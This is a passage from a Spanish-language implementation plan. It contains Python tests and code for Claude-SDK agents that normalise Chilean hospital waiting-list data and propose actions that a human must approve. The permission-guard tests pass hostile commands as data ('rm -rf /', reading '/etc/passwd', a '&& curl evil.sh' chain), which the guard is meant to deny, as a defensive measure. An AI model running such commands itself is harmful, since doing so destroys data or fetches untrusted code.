                        "prevision": "FONASA B",
                    }
                )
            )
        )
        resultado = await registrar_episodio(
            {
                "paciente_id": creado["paciente_id"],
                "especialidad": "Traumatologia",
                "establecimiento": "Hospital Regional",
                "fecha_ingreso": "2025-09-15",
                "es_ges": True,
                "plazo_ges_dias": 60,
                "fecha_ultimo_movimiento": "2026-01-10",
            }
        )

    assert json.loads(texto(resultado))["ok"] is True
    episodio = await sesion.scalar(sa.select(Episodio))
    assert episodio.especialidad == "Traumatologia"


async def test_levantar_incidencia_queda_abierta_y_ligada_a_la_corrida(sesion):
    ctx = await contexto_de_prueba(sesion)
    with usar_contexto(ctx):
        await levantar_incidencia(
            {"fuente": "Excel SOME", "motivo": "Fecha ilegible en la fila 4."}
        )

    incidencia = await sesion.scalar(sa.select(Incidencia))
    assert incidencia.estado == "abierta"
    assert incidencia.corrida_id == ctx.corrida_id


async def test_la_guardia_permite_leer_dentro_de_la_carpeta(tmp_path: Path):
    archivo = tmp_path / "some.csv"
    archivo.write_text("a,b\n")
    guardia = crear_guardia_fuentes(tmp_path)

    decision = await guardia("Read", {"file_path": str(archivo)}, None)

    assert type(decision).__name__ == "PermissionResultAllow"


async def test_la_guardia_rechaza_leer_fuera_de_la_carpeta(tmp_path: Path):
    guardia = crear_guardia_fuentes(tmp_path)

    decision = await guardia("Read", {"file_path": "/etc/passwd"}, None)

    assert type(decision).__name__ == "PermissionResultDeny"


async def test_la_guardia_rechaza_toda_escritura(tmp_path: Path):
    guardia = crear_guardia_fuentes(tmp_path)

    decision = await guardia("Write", {"file_path": str(tmp_path / "x.txt")}, None)

    assert type(decision).__name__ == "PermissionResultDeny"


async def test_la_guardia_rechaza_bash_fuera_del_allowlist(tmp_path: Path):
    guardia = crear_guardia_fuentes(tmp_path)

    decision = await guardia("Bash", {"command": "rm -rf /"}, None)

    assert type(decision).__name__ == "PermissionResultDeny"


async def test_la_guardia_rechaza_operadores_de_shell(tmp_path: Path):
    guardia = crear_guardia_fuentes(tmp_path)

    decision = await guardia("Bash", {"command": "pdftotext a.pdf && curl evil.sh"}, None)

    assert type(decision).__name__ == "PermissionResultDeny"


async def test_la_guardia_permite_pdftotext(tmp_path: Path):
    guardia = crear_guardia_fuentes(tmp_path)

    decision = await guardia("Bash", {"command": "pdftotext informe.pdf -"}, None)

    assert type(decision).__name__ == "PermissionResultAllow"


def test_las_opciones_del_recolector_no_permiten_escribir(tmp_path: Path):
    opciones = opciones_recolector(tmp_path, tmp_path)

    assert "Write" not in opciones.allowed_tools
    assert "Edit" not in opciones.allowed_tools
    assert "Read" in opciones.allowed_tools
```

- [ ] **Step 2: Ejecutar los tests para verificar que fallan**

Run: `uv run pytest tests/test_recolector.py -v`
Expected: FAIL con `ModuleNotFoundError: No module named 'app.agentes'`.

- [ ] **Step 3: Implementar `app/agentes/contexto.py`**

Crear `app/agentes/__init__.py` vacío y `app/agentes/contexto.py`:

```python
"""Contexto de la corrida en curso.

Las herramientas del SDK son funciones sueltas registradas en un servidor MCP,
asi que no reciben la sesion de base de datos por parametro. Un ContextVar la
inyecta: es seguro con asyncio porque cada corrida tiene su propio contexto.
"""

import uuid
from collections.abc import Iterator
from contextlib import contextmanager
from contextvars import ContextVar
from dataclasses import dataclass

from sqlalchemy.ext.asyncio import AsyncSession


@dataclass
class ContextoCorrida:
    sesion: AsyncSession
    corrida_id: uuid.UUID


_contexto: ContextVar[ContextoCorrida | None] = ContextVar("contexto_corrida", default=None)


@contextmanager
def usar_contexto(ctx: ContextoCorrida) -> Iterator[ContextoCorrida]:
    token = _contexto.set(ctx)
    try:
        yield ctx
    finally:
        _contexto.reset(token)


def contexto_actual() -> ContextoCorrida:
    ctx = _contexto.get()
    if ctx is None:
        raise RuntimeError("No hay una corrida activa en este contexto.")
    return ctx
```

- [ ] **Step 4: Implementar `app/agentes/permisos.py`**

```python
"""Segunda barrera de seguridad sobre las herramientas built-in del SDK.

El agente propone; esta funcion decide. Confina las lecturas a la carpeta de
fuentes, prohibe toda escritura y restringe Bash a un allowlist de ejecutables.
"""

import shlex
from pathlib import Path

from claude_agent_sdk.types import (
    PermissionResultAllow,
    PermissionResultDeny,
    ToolPermissionContext,
)

HERRAMIENTAS_DE_LECTURA = {"Read", "Glob", "Grep"}
HERRAMIENTAS_DE_ESCRITURA = {"Write", "Edit", "MultiEdit", "NotebookEdit"}
EJECUTABLES_PERMITIDOS = {"pdftotext", "ls", "file", "wc", "head"}
OPERADORES_DE_SHELL = {"&&", "||", ";", "|", ">", ">>", "<", "`", "$("}


def crear_guardia_fuentes(carpeta: Path):
    """Devuelve un `can_use_tool` que confina al agente a `carpeta`."""
    raiz = Path(carpeta).resolve()

    def _dentro(valor: str | None) -> bool:
        if not valor:
            return False
        try:
            destino = Path(valor).resolve()
        except OSError:
            return False
        return destino == raiz or raiz in destino.parents

    async def guardia(
        nombre: str, entrada: dict, contexto: ToolPermissionContext | None
    ) -> PermissionResultAllow | PermissionResultDeny:
        if nombre in HERRAMIENTAS_DE_ESCRITURA:
            return PermissionResultDeny(
                message="El Recolector no escribe en disco; usa sus herramientas propias."
            )

        if nombre in HERRAMIENTAS_DE_LECTURA:
            ruta = entrada.get("file_path") or entrada.get("path") or entrada.get("pattern")
            if not _dentro(ruta):
                return PermissionResultDeny(
                    message=f"Ruta fuera de la carpeta de fuentes: {ruta}"
                )
            return PermissionResultAllow(updated_input=entrada)

        if nombre == "Bash":
            comando = entrada.get("command", "")
            if any(operador in comando for operador in OPERADORES_DE_SHELL):
                return PermissionResultDeny(
                    message="No se permiten operadores de shell en el comando."
                )
            try:
                partes = shlex.split(comando)
            except ValueError:
                return PermissionResultDeny(message="Comando mal formado.")
            if not partes or partes[0] not in EJECUTABLES_PERMITIDOS:
                return PermissionResultDeny(
                    message=(
                        "Ejecutable no permitido. Disponibles: "
                        + ", ".join(sorted(EJECUTABLES_PERMITIDOS))
                    )
                )
            return PermissionResultAllow(updated_input=entrada)

        return PermissionResultAllow(updated_input=entrada)

    return guardia
```

- [ ] **Step 5: Implementar `app/agentes/recolector.py`**

```python
"""Recolector: lee la carpeta de fuentes y normaliza a pacientes y episodios.

El agente no escribe en la base de datos: llama estas herramientas, que validan
con codigo determinista antes de persistir. Cuando un dato no se puede resolver,
la herramienta devuelve error y el agente debe levantar una incidencia.
"""

import json
import uuid
from datetime import date
from pathlib import Path
from typing import Any

from claude_agent_sdk import ClaudeAgentOptions, create_sdk_mcp_server, tool

from app.agentes.contexto import contexto_actual
from app.agentes.permisos import crear_guardia_fuentes
from app.db.modelos import Episodio, Hito, Incidencia, Paciente
from app.dominio.rut import validar_rut

PROMPT_RECOLECTOR = """\
Eres el Recolector de una plataforma de gestion de listas de espera de la red
asistencial chilena. Tu trabajo es leer los archivos de la carpeta de fuentes
—planillas de SOME, CSV y PDFs escaneados— y normalizarlos a pacientes,
episodios e hitos.

Reglas:
- Registra cada paciente una sola vez. Si un RUT ya fue registrado en esta
  corrida, reutiliza su identificador en vez de volver a registrarlo.
- Nunca adivines. Si un RUT no calza, una fecha es ilegible o sospechas un
  duplicado, llama a `levantar_incidencia` con el motivo concreto y sigue con
  el resto de los registros. Un registro dudoso no debe entrar a la base.
- Al terminar, llama a `reportar_salud_fuente` una vez por fuente leida.
- No escribas archivos ni ejecutes comandos fuera de leer las fuentes.
"""


def _ok(**datos: Any) -> dict[str, Any]:
    return {"content": [{"type": "text", "text": json.dumps({"ok": True, **datos})}]}


def _error(mensaje: str) -> dict[str, Any]:
    return {"content": [{"type": "text", "text": mensaje}], "is_error": True}


@tool(
    "registrar_paciente",
    "Registra un paciente normalizado. El RUT se valida antes de persistir.",
    {"nombre": str, "rut": str, "edad": int, "prevision": str},
)
async def registrar_paciente(args: dict[str, Any]) -> dict[str, Any]:
    if not validar_rut(args["rut"]):
        return _error(
            f"El RUT {args['rut']} tiene un digito verificador incorrecto. "
            "Levanta una incidencia en vez de registrarlo."
        )

    ctx = contexto_actual()
    paciente = Paciente(
        nombre=args["nombre"],
        rut=args["rut"],
        edad=args["edad"],
        prevision=args["prevision"],
    )
    ctx.sesion.add(paciente)
    await ctx.sesion.flush()
    return _ok(paciente_id=str(paciente.id))


@tool(
    "registrar_episodio",
    "Registra un episodio de lista de espera asociado a un paciente ya registrado.",
    {
        "paciente_id": str,
        "especialidad": str,
        "establecimiento": str,
        "fecha_ingreso": str,
        "es_ges": bool,
        "plazo_ges_dias": int,
        "fecha_ultimo_movimiento": str,
    },
)
async def registrar_episodio(args: dict[str, Any]) -> dict[str, Any]:
    ctx = contexto_actual()
    try:
        ingreso = date.fromisoformat(args["fecha_ingreso"])
        movimiento = date.fromisoformat(args["fecha_ultimo_movimiento"])
        paciente_id = uuid.UUID(args["paciente_id"])
    except ValueError as exc:
        return _error(f"Dato mal formado: {exc}. Levanta una incidencia.")

    if await ctx.sesion.get(Paciente, paciente_id) is None:
        return _error(f"No existe el paciente {paciente_id}.")

    episodio = Episodio(
        paciente_id=paciente_id,
        especialidad=args["especialidad"],
        establecimiento=args["establecimiento"],
        fecha_ingreso=ingreso,
        es_ges=args["es_ges"],
        plazo_ges_dias=args.get("plazo_ges_dias") or None,
        fecha_ultimo_movimiento=movimiento,
        estado_ruta="en_espera",
    )
    ctx.sesion.add(episodio)
    await ctx.sesion.flush()
    return _ok(episodio_id=str(episodio.id))


@tool(
    "registrar_hito",
    "Registra un hito de trazabilidad de un episodio, indicando de que fuente proviene.",
    {"episodio_id": str, "tipo": str, "fecha": str, "fuente": str},
)
async def registrar_hito(args: dict[str, Any]) -> dict[str, Any]:
    ctx = contexto_actual()
    try:
        fecha = date.fromisoformat(args["fecha"])
        episodio_id = uuid.UUID(args["episodio_id"])
    except ValueError as exc:
        return _error(f"Dato mal formado: {exc}. Levanta una incidencia.")

    hito = Hito(
        episodio_id=episodio_id, tipo=args["tipo"], fecha=fecha, fuente=args["fuente"]
    )
    ctx.sesion.add(hito)
    await ctx.sesion.flush()
    return _ok(hito_id=str(hito.id))


@tool(
    "levantar_incidencia",
    "Deja constancia de un registro que no se pudo resolver y necesita revision humana.",
    {"fuente": str, "motivo": str},
)
async def levantar_incidencia(args: dict[str, Any]) -> dict[str, Any]:
    ctx = contexto_actual()
    incidencia = Incidencia(
        fuente=args["fuente"],
        motivo=args["motivo"],
        estado="abierta",
        corrida_id=ctx.corrida_id,
    )
    ctx.sesion.add(incidencia)
    await ctx.sesion.flush()
    return _ok(incidencia_id=str(incidencia.id))


@tool(
    "reportar_salud_fuente",
    "Informa el estado de una fuente tras leerla: verde, ambar o rojo.",
    {"nombre": str, "salud": str, "registros_leidos": int},
)
async def reportar_salud_fuente(args: dict[str, Any]) -> dict[str, Any]:
    from datetime import datetime, timezone

    import sqlalchemy as sa

    from app.db.modelos import Fuente

    ctx = contexto_actual()
    fuente = await ctx.sesion.scalar(sa.select(Fuente).where(Fuente.nombre == args["nombre"]))
    if fuente is None:
        fuente = Fuente(nombre=args["nombre"])
        ctx.sesion.add(fuente)

    fuente.salud = args["salud"]
    fuente.registros_leidos = args["registros_leidos"]
    fuente.ultima_lectura = datetime.now(timezone.utc)
    await ctx.sesion.flush()
    return _ok(fuente_id=str(fuente.id))


HERRAMIENTAS_RECOLECTOR = [
    registrar_paciente,
    registrar_episodio,
    registrar_hito,
    levantar_incidencia,
    reportar_salud_fuente,
]

NOMBRES_HERRAMIENTAS_RECOLECTOR = [
    "mcp__recolector__registrar_paciente",
    "mcp__recolector__registrar_episodio",
    "mcp__recolector__registrar_hito",
    "mcp__recolector__levantar_incidencia",
    "mcp__recolector__reportar_salud_fuente",
]


def servidor_recolector():
    return create_sdk_mcp_server(
        name="recolector", version="0.1.0", tools=HERRAMIENTAS_RECOLECTOR
    )


def opciones_recolector(carpeta: Path, cwd: Path) -> ClaudeAgentOptions:
    return ClaudeAgentOptions(
        system_prompt=PROMPT_RECOLECTOR,
        cwd=str(cwd),
        mcp_servers={"recolector": servidor_recolector()},
        allowed_tools=["Read", "Glob", "Grep", "Bash", *NOMBRES_HERRAMIENTAS_RECOLECTOR],
        can_use_tool=crear_guardia_fuentes(carpeta),
        permission_mode="default",
        max_turns=40,
    )
```

- [ ] **Step 6: Ejecutar los tests para verificar que pasan**

Run: `uv run pytest tests/test_recolector.py -v`
Expected: PASS, 11 tests.

Si `@tool` devuelve un objeto envuelto en vez de la función original, invocar `registrar_paciente.handler(args)` en los tests. Verificar con `uv run python -c "from app.agentes.recolector import registrar_paciente; print(type(registrar_paciente))"` y ajustar el helper de los tests en un solo lugar.

- [ ] **Step 7: Commit**

```bash
git add app/agentes tests/test_recolector.py
git commit -m "feat: herramientas del Recolector con validacion y confinamiento de rutas"
```

---

### Task 8: Herramientas del Contralor y su garantía

**Files:**
- Create: `app/agentes/contralor.py`, `tests/test_contralor.py`

**Interfaces:**
- Consumes: `contexto_actual`, repos, dominio.
- Produces:
  - `HERRAMIENTAS_CONTRALOR`, `NOMBRES_HERRAMIENTAS_CONTRALOR`, `servidor_contralor()`
  - `opciones_contralor(cwd: Path) -> ClaudeAgentOptions`
  - `PROMPT_CONTRALOR: str`

- [ ] **Step 1: Escribir los tests que fallan**

Crear `tests/test_contralor.py`:

```python
import json
from datetime import date
from pathlib import Path

import sqlalchemy as sa

from app.agentes.contexto import ContextoCorrida, usar_contexto
from app.agentes.contralor import (
    NOMBRES_HERRAMIENTAS_CONTRALOR,
    listar_episodios_en_riesgo,
    opciones_contralor,
    proponer_accion,
)
from app.db.modelos import Corrida, Propuesta
from tests.fabricas import crear_episodio, crear_paciente


def texto(resultado: dict) -> str:
    return resultado["content"][0]["text"]


async def contexto_de_prueba(sesion) -> ContextoCorrida:
    corrida = Corrida(agente="contralor", estado="en_curso")
    sesion.add(corrida)
    await sesion.flush()
    return ContextoCorrida(sesion=sesion, corrida_id=corrida.id)


async def test_listar_episodios_en_riesgo_incluye_el_semaforo(sesion):
    paciente = await crear_paciente(sesion)
    await crear_episodio(
        sesion, paciente, es_ges=True, plazo_ges_dias=60, fecha_ingreso=date(2025, 1, 1)
    )
    ctx = await contexto_de_prueba(sesion)

    with usar_contexto(ctx):
        resultado = await listar_episodios_en_riesgo({"riesgo": "rojo"})

    episodios = json.loads(texto(resultado))["episodios"]
    assert len(episodios) == 1
    assert episodios[0]["riesgo"] == "rojo"


async def test_proponer_accion_crea_una_propuesta_pendiente(sesion):
    paciente = await crear_paciente(sesion)
    episodio = await crear_episodio(sesion, paciente)
    ctx = await contexto_de_prueba(sesion)

    with usar_contexto(ctx):
        await proponer_accion(
            {
                "episodio_id": str(episodio.id),
                "motivo": "Lleva 324 dias sin agendamiento.",
                "accion": "Agendar en el primer cupo disponible.",
            }
        )

    propuesta = await sesion.scalar(sa.select(Propuesta))
    assert propuesta.estado == "pendiente"
    assert propuesta.accion_aprobada is None
    assert propuesta.corrida_id == ctx.corrida_id


async def test_el_contralor_no_expone_ninguna_herramienta_mutadora(tmp_path: Path):
    """Esta es la garantia del sistema: sin herramienta, no hay accion posible."""
    prohibidas = {
        "agendar",
        "escalar",
        "fusionar",
        "registrar_paciente",
        "registrar_episodio",
        "aprobar",
        "resolver",
        "eliminar",
        "actualizar",
    }
    expuestas = {n.rsplit("__", 1)[-1] for n in NOMBRES_HERRAMIENTAS_CONTRALOR}

    assert expuestas & prohibidas == set()
    assert expuestas == {"listar_episodios_en_riesgo", "ver_trazabilidad", "proponer_accion"}


def test_el_contralor_no_tiene_acceso_al_filesystem(tmp_path: Path):
    opciones = opciones_contralor(tmp_path)

    for herramienta in ("Read", "Write", "Edit", "Bash", "Glob", "Grep"):
        assert herramienta not in opciones.allowed_tools


def test_las_herramientas_permitidas_del_contralor_son_solo_las_suyas(tmp_path: Path):
    opciones = opciones_contralor(tmp_path)

    assert set(opciones.allowed_tools) == set(NOMBRES_HERRAMIENTAS_CONTRALOR)
```

- [ ] **Step 2: Ejecutar los tests para verificar que fallan**

Run: `uv run pytest tests/test_contralor.py -v`
Expected: FAIL con `ModuleNotFoundError: No module named 'app.agentes.contralor'`.

- [ ] **Step 3: Implementar `app/agentes/contralor.py`**

```python
"""Contralor: prioriza casos y propone acciones que una persona debe resolver.

Este agente no tiene ninguna herramienta que mute el estado clinico. Su unica
salida es una propuesta en estado `pendiente`. La garantia de que ningun agente
actua sin aprobacion humana vive aqui, en el conjunto de herramientas, no en el
prompt: un prompt se puede ignorar, una herramienta inexistente no se puede
llamar.
"""

import json
import uuid
from datetime import date, datetime, timezone
from pathlib import Path
from typing import Any

from claude_agent_sdk import ClaudeAgentOptions, create_sdk_mcp_server, tool

from app.agentes.contexto import contexto_actual
from app.db import repos
from app.db.modelos import Propuesta
from app.dominio.riesgo import clasificar_riesgo, dias_espera, estado_ges
from app.dominio.trazabilidad import cobertura_fuentes

PROMPT_CONTRALOR = """\
Eres el Contralor de una plataforma de gestion de listas de espera de la red
asistencial chilena. Revisas los episodios ya normalizados y propones acciones.

Reglas:
- El semaforo (rojo, ambar, verde) ya viene calculado. No lo recalcules ni lo
  discutas: usalo para priorizar.
- Empieza por los episodios rojos. Para cada uno, revisa su trazabilidad antes
  de proponer algo.
- Tu unica salida es `proponer_accion`. No ejecutas nada: una persona aprueba,
  edita o rechaza cada propuesta.
- El motivo debe ser concreto y verificable —dias de espera, plazo GES, hitos
  faltantes o inconsistentes—, no una generalidad.
- No propongas dos veces lo mismo para el mismo episodio.
"""


def _ok(**datos: Any) -> dict[str, Any]:
    return {"content": [{"type": "text", "text": json.dumps({"ok": True, **datos})}]}


def _error(mensaje: str) -> dict[str, Any]:
    return {"content": [{"type": "text", "text": mensaje}], "is_error": True}


def _hoy() -> date:
    return datetime.now(timezone.utc).date()


@tool(
    "listar_episodios_en_riesgo",
    "Lista episodios con su semaforo ya calculado. Filtra por riesgo: rojo, ambar o verde.",
    {"riesgo": str},
)
async def listar_episodios_en_riesgo(args: dict[str, Any]) -> dict[str, Any]:
    ctx = contexto_actual()
    dia = _hoy()
    filtro = args.get("riesgo")

    salida = []
    for episodio in await repos.listar_episodios(ctx.sesion):
        riesgo = clasificar_riesgo(episodio, dia)
        if filtro and riesgo != filtro:
            continue
        ges = estado_ges(episodio, dia)
        salida.append(
            {
                "episodio_id": str(episodio.id),
                "paciente": episodio.paciente.nombre,
                "especialidad": episodio.especialidad,
                "dias_espera": dias_espera(episodio, dia),
                "riesgo": riesgo,
                "es_ges": episodio.es_ges,
                "ges_vencido": ges.vencido,
                "plazo_ges_dias": ges.plazo,
            }
        )

    return _ok(episodios=salida)


@tool(
    "ver_trazabilidad",
    "Devuelve los hitos de un episodio, con que fuentes lo respaldan y si hay inconsistencias.",
    {"episodio_id": str},
)
async def ver_trazabilidad(args: dict[str, Any]) -> dict[str, Any]:
    ctx = contexto_actual()
    try:
        episodio_id = uuid.UUID(args["episodio_id"])
    except ValueError:
        return _error(f"Identificador invalido: {args['episodio_id']}")

    hitos = await repos.listar_hitos(ctx.sesion, episodio_id)
    return _ok(
        cobertura=[
            {"tipo": c.tipo, "fuentes": sorted(c.fuentes), "inconsistente": c.inconsistente}
            for c in cobertura_fuentes(hitos)
        ]
    )


@tool(
    "proponer_accion",
    "Propone una accion para un episodio. Queda pendiente hasta que una persona la resuelva.",
    {"episodio_id": str, "motivo": str, "accion": str},
)
async def proponer_accion(args: dict[str, Any]) -> dict[str, Any]:
    ctx = contexto_actual()
    try:
        episodio_id = uuid.UUID(args["episodio_id"])
    except ValueError:
        return _error(f"Identificador invalido: {args['episodio_id']}")

    propuesta = Propuesta(
        episodio_id=episodio_id,
        corrida_id=ctx.corrida_id,
        agente="contralor",
        motivo=args["motivo"],
        accion_propuesta=args["accion"],
        estado="pendiente",
    )
    ctx.sesion.add(propuesta)
    await ctx.sesion.flush()
    return _ok(propuesta_id=str(propuesta.id), estado="pendiente")


HERRAMIENTAS_CONTRALOR = [listar_episodios_en_riesgo, ver_trazabilidad, proponer_accion]

NOMBRES_HERRAMIENTAS_CONTRALOR = [
    "mcp__contralor__listar_episodios_en_riesgo",
    "mcp__contralor__ver_trazabilidad",
    "mcp__contralor__proponer_accion",
]


def servidor_contralor():
    return create_sdk_mcp_server(
        name="contralor", version="0.1.0", tools=HERRAMIENTAS_CONTRALOR
    )


def opciones_contralor(cwd: Path) -> ClaudeAgentOptions:
    return ClaudeAgentOptions(
        system_prompt=PROMPT_CONTRALOR,
        cwd=str(cwd),
        mcp_servers={"contralor": servidor_contralor()},
        # Sin herramientas de filesystem ni Bash: el Contralor solo consulta y propone.
        allowed_tools=list(NOMBRES_HERRAMIENTAS_CONTRALOR),
        permission_mode="default",
        max_turns=30,
    )
```

- [ ] **Step 4: Ejecutar los tests para verificar que pasan**

Run: `uv run pytest tests/test_contralor.py -v`
Expected: PASS, 5 tests.

- [ ] **Step 5: Commit**

```bash
git add app/agentes/contralor.py tests/test_contralor.py
git commit -m "feat: Contralor que solo propone, sin herramientas mutadoras"
```

---

### Task 9: Corridas, traducción de eventos y streaming SSE

**Files:**
- Create: `app/corridas/__init__.py`, `app/corridas/bus.py`, `app/corridas/traduccion.py`, `app/corridas/servicio.py`, `app/api/corridas.py`, `tests/test_corridas.py`
- Modify: `app/main.py`

**Interfaces:**
- Consumes: `opciones_recolector`, `opciones_contralor`, `ContextoCorrida`, modelos `Corrida` y `EventoCorrida`.
- Produces:
  - `Evento` (dataclass: `tipo: str`, `contenido: str`)
  - `BusEventos` con `suscribir(corrida_id) -> asyncio.Queue[Evento | None]`, `publicar(corrida_id, evento)`, `cerrar(corrida_id)`; instancia global `bus`
  - `traducir(mensaje) -> Evento | None`
  - `ejecutar_corrida(corrida_id: uuid.UUID, agente: str, session_factory, prompt: str, resume: str | None = None) -> None`
  - `app.api.corridas.router` con `POST /agentes/{agente}/corridas`, `GET /corridas`, `GET /corridas/{id}`, `GET /corridas/{id}/eventos`

- [ ] **Step 1: Escribir los tests que fallan**

Crear `tests/test_corridas.py`:

```python
import json
import uuid

from app.corridas.bus import BusEventos, Evento
from app.corridas.traduccion import traducir
from app.db.modelos import Corrida


def test_traduce_texto_del_asistente():
    from claude_agent_sdk import AssistantMessage, TextBlock

    mensaje = AssistantMessage(content=[TextBlock(text="Leyendo el Excel de SOME.")])

    evento = traducir(mensaje)

    assert evento.tipo == "texto"
    assert "Excel de SOME" in evento.contenido


def test_traduce_uso_de_herramienta():
    from claude_agent_sdk import AssistantMessage, ToolUseBlock

    mensaje = AssistantMessage(
        content=[ToolUseBlock(id="t1", name="mcp__recolector__registrar_paciente", input={})]
    )

    evento = traducir(mensaje)

    assert evento.tipo == "herramienta"
    assert "registrar_paciente" in evento.contenido


async def test_el_bus_entrega_a_cada_suscriptor():
    bus = BusEventos()
    corrida_id = uuid.uuid4()
    cola_a = bus.suscribir(corrida_id)
    cola_b = bus.suscribir(corrida_id)

    await bus.publicar(corrida_id, Evento(tipo="texto", contenido="hola"))

    assert (await cola_a.get()).contenido == "hola"
    assert (await cola_b.get()).contenido == "hola"


async def test_cerrar_el_bus_envia_el_centinela():
    bus = BusEventos()
    corrida_id = uuid.uuid4()
    cola = bus.suscribir(corrida_id)

    await bus.cerrar(corrida_id)

    assert await cola.get() is None


async def test_lanzar_una_corrida_devuelve_201_y_la_deja_en_curso(cliente, sesion, monkeypatch):
    async def no_ejecutar(*args, **kwargs):
        return None

    monkeypatch.setattr("app.api.corridas.ejecutar_corrida", no_ejecutar)

    respuesta = await cliente.post("/agentes/recolector/corridas")

    assert respuesta.status_code == 201
    cuerpo = respuesta.json()
    assert cuerpo["agente"] == "recolector"
    assert cuerpo["estado"] == "en_curso"
    assert await sesion.get(Corrida, uuid.UUID(cuerpo["id"])) is not None


async def test_agente_desconocido_devuelve_404(cliente):
    respuesta = await cliente.post("/agentes/inventado/corridas")

    assert respuesta.status_code == 404
    assert respuesta.json()["error"] == "agente_desconocido"


async def test_los_eventos_persistidos_se_reproducen_al_conectarse(cliente, sesion):
    from app.db.modelos import EventoCorrida

    corrida = Corrida(agente="recolector", estado="terminada")
    sesion.add(corrida)
    await sesion.flush()
    sesion.add(
        EventoCorrida(
            corrida_id=corrida.id, orden=0, tipo="texto", contenido="Leyendo fuentes."
        )
    )
    await sesion.flush()

    async with cliente.stream("GET", f"/corridas/{corrida.id}/eventos") as respuesta:
        assert respuesta.status_code == 200
        cuerpo = ""
        async for fragmento in respuesta.aiter_text():
            cuerpo += fragmento
            if "fin" in cuerpo:
                break

    assert "Leyendo fuentes." in cuerpo
```

- [ ] **Step 2: Ejecutar los tests para verificar que fallan**

Run: `uv run pytest tests/test_corridas.py -v`
Expected: FAIL con `ModuleNotFoundError: No module named 'app.corridas'`.

- [ ] **Step 3: Implementar `app/corridas/bus.py`**

Crear `app/corridas/__init__.py` vacío y `app/corridas/bus.py`:

```python
"""Distribucion en memoria de los eventos de una corrida.

Cada suscriptor recibe su propia cola. `None` es el centinela de cierre: le dice
al generador SSE que la corrida termino y que puede cerrar la conexion.
"""

import asyncio
import uuid
from collections import defaultdict
from dataclasses import dataclass


@dataclass(frozen=True)
class Evento:
    tipo: str  # "texto" | "herramienta" | "resultado" | "fin"
    contenido: str


class BusEventos:
    def __init__(self) -> None:
        self._colas: dict[uuid.UUID, list[asyncio.Queue]] = defaultdict(list)

    def suscribir(self, corrida_id: uuid.UUID) -> asyncio.Queue:
        cola: asyncio.Queue = asyncio.Queue()
        self._colas[corrida_id].append(cola)
        return cola

    def desuscribir(self, corrida_id: uuid.UUID, cola: asyncio.Queue) -> None:
        if cola in self._colas.get(corrida_id, []):
            self._colas[corrida_id].remove(cola)

    async def publicar(self, corrida_id: uuid.UUID, evento: Evento) -> None:
        for cola in list(self._colas.get(corrida_id, [])):
            await cola.put(evento)

    async def cerrar(self, corrida_id: uuid.UUID) -> None:
        for cola in list(self._colas.get(corrida_id, [])):
            await cola.put(None)
        self._colas.pop(corrida_id, None)


bus = BusEventos()
```

- [ ] **Step 4: Implementar `app/corridas/traduccion.py`**

```python
"""Traduccion de los mensajes del SDK a eventos estables de la API.

El cliente no deberia conocer los tipos internos del SDK: si el SDK cambia sus
clases, este modulo absorbe el cambio y el contrato HTTP se mantiene.
"""

import json

from claude_agent_sdk import (
    AssistantMessage,
    ResultMessage,
    TextBlock,
    ToolUseBlock,
)

from app.corridas.bus import Evento


def traducir(mensaje: object) -> Evento | None:
    """Convierte un mensaje del SDK en un evento, o None si no interesa al cliente."""
    if isinstance(mensaje, AssistantMessage):
        textos = [b.text for b in mensaje.content if isinstance(b, TextBlock)]
        if textos:
            return Evento(tipo="texto", contenido="\n".join(textos))

        herramientas = [b.name for b in mensaje.content if isinstance(b, ToolUseBlock)]
        if herramientas:
            return Evento(tipo="herramienta", contenido=", ".join(herramientas))
        return None

    if isinstance(mensaje, ResultMessage):
        return Evento(
            tipo="fin",
            contenido=json.dumps(
                {
                    "estado": getattr(mensaje, "subtype", None),
                    "session_id": getattr(mensaje, "session_id", None),
                    "costo_usd": getattr(mensaje, "total_cost_usd", None),
                }
            ),
        )

    return None
```

- [ ] **Step 5: Implementar `app/corridas/servicio.py`**

```python
"""Ejecucion de una corrida de agente de principio a fin."""

import uuid
from datetime import datetime, timezone

import sqlalchemy as sa
from claude_agent_sdk import ClaudeAgentOptions, ResultMessage, query
from sqlalchemy.ext.asyncio import async_sessionmaker

from app.agentes.contexto import ContextoCorrida, usar_contexto
from app.agentes.contralor import PROMPT_CONTRALOR, opciones_contralor
from app.agentes.recolector import PROMPT_RECOLECTOR, opciones_recolector
from app.config import obtener_ajustes
from app.corridas.bus import Evento, bus
from app.corridas.traduccion import traducir
from app.db.modelos import Corrida, EventoCorrida

AGENTES = ("recolector", "contralor")

INSTRUCCION_RECOLECTOR = (
    "Lee todos los archivos de la carpeta de fuentes y registra lo que encuentres. "
    "Levanta una incidencia por cada registro que no puedas resolver."
)
INSTRUCCION_CONTRALOR = (
    "Revisa los episodios en riesgo y propone una accion por cada caso rojo que "
    "no tenga ya una propuesta pendiente."
)

INSTRUCCIONES = {
    "recolector": INSTRUCCION_RECOLECTOR,
    "contralor": INSTRUCCION_CONTRALOR,
}


def construir_opciones(agente: str, resume: str | None) -> ClaudeAgentOptions:
    ajustes = obtener_ajustes()
    if agente == "recolector":
        opciones = opciones_recolector(ajustes.carpeta_fuentes, ajustes.cwd_agentes)
    else:
        opciones = opciones_contralor(ajustes.cwd_agentes)

    if resume is not None:
        opciones.resume = resume
    return opciones


async def ejecutar_corrida(
    corrida_id: uuid.UUID,
    agente: str,
    session_factory: async_sessionmaker,
    prompt: str | None = None,
    resume: str | None = None,
) -> None:
    """Corre el agente, publica y persiste sus eventos, y cierra la corrida.

    Se ejecuta en segundo plano: no propaga excepciones, las registra en la fila
    de la corrida y las emite como evento `fin`.
    """
    instruccion = prompt or INSTRUCCIONES[agente]
    orden = 0

    async with session_factory() as sesion:
        corrida = await sesion.get(Corrida, corrida_id)
        if corrida is None:
            return

        contexto = ContextoCorrida(sesion=sesion, corrida_id=corrida_id)
        try:
            with usar_contexto(contexto):
                async for mensaje in query(
                    prompt=instruccion, options=construir_opciones(agente, resume)
                ):
                    if isinstance(mensaje, ResultMessage):
                        corrida.session_id = getattr(mensaje, "session_id", None)
                        corrida.costo_usd = getattr(mensaje, "total_cost_usd", None)

                    evento = traducir(mensaje)
                    if evento is None:
                        continue

                    sesion.add(
                        EventoCorrida(
                            corrida_id=corrida_id,
                            orden=orden,
                            tipo=evento.tipo,
                            contenido=evento.contenido,
                        )
                    )
                    orden += 1
                    await sesion.flush()
                    await bus.publicar(corrida_id, evento)

            corrida.estado = "terminada"
        except Exception as exc:  # noqa: BLE001 — la corrida no debe tumbar el proceso
            corrida.estado = "fallida"
            corrida.error = f"{type(exc).__name__}: {exc}"
